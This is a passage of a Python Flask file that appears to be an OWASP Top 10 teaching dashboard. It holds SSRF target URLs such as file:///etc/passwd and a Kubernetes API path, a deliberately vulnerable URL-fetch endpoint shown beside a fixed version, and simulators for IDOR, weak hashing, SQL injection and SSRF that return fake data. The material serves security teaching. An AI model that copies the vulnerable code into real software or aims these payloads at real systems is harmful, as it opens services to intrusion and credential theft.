        {"url": "file:///etc/passwd",                                                  "target": "Local filesystem",  "data": "Read any file the web process can access", "severity": "HIGH"},
        {"url": "http://kubernetes.default.svc/api/v1/namespaces",                    "target": "K8s API server",    "data": "Kubernetes cluster API → pod control, secret access", "severity": "CRITICAL"},
        {"url": "http://localhost:5432",                                                "target": "PostgreSQL",        "data": "Internal DB port probing → service fingerprinting", "severity": "MEDIUM"},
    ]
    vuln_code = '''# VULNERABLE — server fetches any URL the user provides
@app.post("/api/fetch-preview")
def fetch_preview():
    url = request.json["url"]
    response = requests.get(url)   # ← SSRF: fetches internal URLs too!
    return {"content": response.text[:1000]}'''

    secure_code = '''import ipaddress, socket
from urllib.parse import urlparse

ALLOWED_SCHEMES = {"http", "https"}
BLOCKED_NETWORKS = [
    ipaddress.ip_network("10.0.0.0/8"),
    ipaddress.ip_network("172.16.0.0/12"),
    ipaddress.ip_network("192.168.0.0/16"),
    ipaddress.ip_network("169.254.0.0/16"),  # link-local (AWS metadata!)
    ipaddress.ip_network("127.0.0.0/8"),     # loopback
]

def is_safe_url(url: str) -> bool:
    parsed = urlparse(url)
    if parsed.scheme not in ALLOWED_SCHEMES:
        return False
    ip = socket.gethostbyname(parsed.hostname)
    ip_obj = ipaddress.ip_address(ip)
    return not any(ip_obj in net for net in BLOCKED_NETWORKS)

@app.post("/api/fetch-preview")
def fetch_preview():
    url = request.json["url"]
    if not is_safe_url(url):
        abort(400, "URL not allowed")  # blocks ALL internal addresses
    response = requests.get(url, timeout=5, allow_redirects=False)
    return {"content": response.text[:1000]}'''

    prompts = [
        {"label": "Find SSRF in Codebase", "text": "Scan this codebase for Server-Side Request Forgery (SSRF) vulnerabilities. Look for: (1) requests.get/post with user-controlled URLs, (2) urllib.urlopen with user input, (3) webhook endpoints that fetch URLs, (4) PDF/image generators that load external resources, (5) XML parsers that may resolve external entities (XXE). For each: show the vulnerable code, the attack URL, and the fix."},
        {"label": "Build SSRF Defense", "text": "Write a comprehensive SSRF prevention library in Python that: (1) validates URLs against RFC 3986, (2) resolves DNS and blocks all RFC 1918 + link-local + loopback addresses, (3) blocks dangerous schemes (file://, gopher://, dict://), (4) prevents DNS rebinding attacks by checking IP after DNS resolution, (5) handles redirects safely. Make it a reusable decorator."},
        {"label": "Cloud Metadata Protection", "text": "Explain the AWS IMDSv1 vs IMDSv2 metadata endpoint difference. Why does IMDSv2 prevent SSRF attacks? Write Terraform code to enforce IMDSv2 on all EC2 instances and explain the additional network controls (VPC endpoint policies, WAF rules) that provide defense in depth against SSRF targeting cloud metadata."},
    ]
    return {"attack_paths": attack_paths, "vuln_code": vuln_code, "secure_code": secure_code, "prompts": prompts}


# ══════════════════════════════════════════════════════════════════════════════
# INTERACTIVE ATTACK SIMULATORS (POST endpoints)
# ══════════════════════════════════════════════════════════════════════════════

@app.post("/api/attack/idor")
def attack_idor():
    user_id = str(request.json.get("user_id", "1001"))
    if user_id in FAKE_USERS:
        user = FAKE_USERS[user_id]
        is_own = user_id == "1001"
        return jsonify({
            "query": f"SELECT * FROM users WHERE id = {user_id}",
            "result": user,
            "is_own": is_own,
            "warning": None if is_own else f"⚠ You accessed {user['name']}'s data without permission!",
            "is_admin": user["role"] == "ADMIN",
        })
    return jsonify({"error": f"User {user_id} not found. Try: 1001, 1002, 1003, 1004"}), 404


@app.post("/api/attack/crypto")
def attack_crypto():
    password = request.json.get("password", "")[:72]
    if not password:
        return jsonify({"error": "Enter a password"}), 400
    md5  = hashlib.md5(password.encode()).hexdigest()
    sha1 = hashlib.sha1(password.encode()).hexdigest()
    sha256 = hashlib.sha256(password.encode()).hexdigest()
    known = {r["hash_md5"]: r["plain"] for r in PASSWORD_DB}
    cracked = known.get(md5)
    common  = password.lower() in ["password","123456","qwerty","iloveyou","letmein","password123","admin","welcome"]
    crack_time = "< 1 second (rainbow table)" if (cracked or common) else "Milliseconds (common word)" if len(password) < 8 else "Minutes–Hours (GPU brute force)"
    return jsonify({
        "password": password,
        "md5": md5, "sha1": sha1, "sha256": sha256,
        "cracked": cracked,
        "in_common_list": common,
        "estimated_crack_time_md5": crack_time,
        "verdict": "UNSAFE — use bcrypt/argon2 + salt" if (cracked or common or len(password) < 12) else "Stronger, but STILL store with bcrypt",
    })


@app.post("/api/attack/sqli")
def attack_sqli():
    payload = request.json.get("payload", "")
    safe_inputs = ["arjun", "priya", "rahul"]
    is_injection = any(c in payload for c in ["'", '"', ";", "--", "OR", "UNION", "DROP", "="])
    query = f"SELECT * FROM grades WHERE name = '{payload}'"
    if is_injection and ("OR" in payload.upper() or "1=1" in payload):
        result = [{"name": u["name"], "gpa": u["gpa"]} for u in FAKE_USERS.values() if u["gpa"]]
        outcome = "ALL students' grades returned — full table dump!"
        injected = True
    elif payload.lower() in safe_inputs:
        user = next((u for u in FAKE_USERS.values() if u["name"].split()[0].lower() == payload.lower()), None)
        result = [{"name": user["name"], "gpa": user["gpa"]}] if user else []
        outcome = f"Normal result: {len(result)} row(s)"
        injected = False
    else:
        result = []
        outcome = f"0 rows returned for '{payload}'"
        injected = False
    return jsonify({"query": query, "result": result, "injected": injected, "outcome": outcome, "is_dangerous": is_injection})


@app.post("/api/attack/ssrf")
def attack_ssrf():
    url = request.json.get("url", "")
    import ipaddress, socket
    from urllib.parse import urlparse
    INTERNAL = [
        ipaddress.ip_network("10.0.0.0/8"),    ipaddress.ip_network("172.16.0.0/12"),
        ipaddress.ip_network("192.168.0.0/16"), ipaddress.ip_network("169.254.0.0/16"),
        ipaddress.ip_network("127.0.0.0/8"),
    ]
    parsed = urlparse(url)
    is_internal = False
    resolved_ip = None
    verdict = "ALLOWED"
    data_leaked = None

    if parsed.scheme == "file":
        is_internal = True; verdict = "BLOCKED (file:// scheme)"
    elif parsed.hostname:
        try:
            resolved_ip = socket.gethostbyname(parsed.hostname)
            ip_obj = ipaddress.ip_address(resolved_ip)
            if any(ip_obj in net for net in INTERNAL):
                is_internal = True
                if "169.254" in resolved_ip:
                    verdict = "SSRF → AWS Metadata!"; data_leaked = "AccessKeyId: AKIA..., SecretKey: wJalrX..., Token: AQoXnyc..."
                elif "localhost" in url or "127." in resolved_ip:
                    verdict = "SSRF → localhost"; data_leaked = "Internal service response (Redis, PostgreSQL, etc.)"
                else:
                    verdict = "SSRF → Internal network"; data_leaked = "Internal service at " + url
        except Exception:
            resolved_ip = "DNS resolution failed"

    return jsonify({
        "url": url, "resolved_ip": resolved_ip,
        "is_internal": is_internal, "verdict": verdict,
        "data_leaked": data_leaked,
        "blocked_by_safe_impl": is_internal,
    })


# ══════════════════════════════════════════════════════════════════════════════
# ROUTES
# ══════════════════════════════════════════════════════════════════════════════

RUNNERS = {"a01":run_a01,"a02":run_a02,"a03":run_a03,"a04":run_a04,"a05":run_a05,
           "a06":run_a06,"a07":run_a07,"a08":run_a08,"a09":run_a09,"a10":run_a10}

@app.route("/")
def index():
    return render_template("index.html", owasp=OWASP)

@app.route("/api/run/<demo_id>")
def api_run(demo_id):
    fn = RUNNERS.get(demo_id)
    return jsonify(fn()) if fn else (jsonify({"error": "Not found"}), 404)

@app.route("/api/owasp")
def api_owasp():
    return jsonify(OWASP)


if __name__ == "__main__":
    print("╔══════════════════════════════════════════════════════╗")
    print("║  OWASP Top 10 — Interactive Demo Dashboard           ║")
    print("║  Open: http://localhost:5001                          ║")
    print("╚══════════════════════════════════════════════════════╝")
    app.run(debug=True, port=5001)
